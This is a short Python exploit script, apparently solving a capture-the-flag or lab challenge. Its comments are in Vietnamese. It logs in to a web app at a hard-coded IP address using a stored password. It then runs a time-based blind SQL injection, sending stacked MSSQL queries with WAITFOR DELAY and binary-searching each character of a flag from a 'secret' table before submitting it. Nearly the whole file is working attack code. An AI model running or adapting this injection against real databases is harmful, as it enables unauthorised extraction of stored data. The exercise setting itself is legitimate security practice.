import requests

# ========== CẤU HÌNH ========== #
LOGIN_ENDPOINT = "http://113.171.248.61:8005/login.php"
SQLI_1_ENDPOINT = "http://113.171.248.61:8005/sqli2.php"
FLAG_SUBMIT_ENDPOINT = "http://113.171.248.61:8005/sqli_submit.php"
USERNAME = "user"
PASSWORD = "Abc123!@#"

def exploit_flag():
    session = requests.Session()
    
    # Đăng nhập
    r = session.post(LOGIN_ENDPOINT, data={
        'username': USERNAME,
        'password': PASSWORD
    })

    flag = ""
    idx = 1

    while idx <= 16:
        low = 48  # kí tự ASCII nhỏ nhất trong flag (có thể thay đổi tùy charset)
        high = 122  # kí tự ASCII lớn nhất
        mid = 0

        while low < high:
            mid = (low + high) // 2
            payload = f"""1'; IF ((SELECT TOP 1 ASCII(SUBSTRING(flag,{idx},1)) FROM secret) <= {mid}) WAITFOR DELAY '0:0:4'--"""
            
            try:
                r = session.get(SQLI_1_ENDPOINT, params={'nickname': payload})
                delay = r.elapsed.total_seconds()
            except requests.exceptions.ReadTimeout:
                # set nếu timeout thì chắc chắn có delay =10 → true
                delay = 10

            if delay > 4.8: #chall 1 thì set 4, chall 2 thì set 4.8
                high = mid
            else:
                low = mid + 1
        #điều kiện dừng là low>=high

        flag += chr(low)
        print(f"[+] Found character {idx}: {chr(low)} → {flag}")
        idx += 1

    print("[✔] FLAG:", flag)

    # submit flag
    r = session.get(FLAG_SUBMIT_ENDPOINT, params={'password': flag})
    print(r.text)

if __name__ == "__main__":
    exploit_flag()
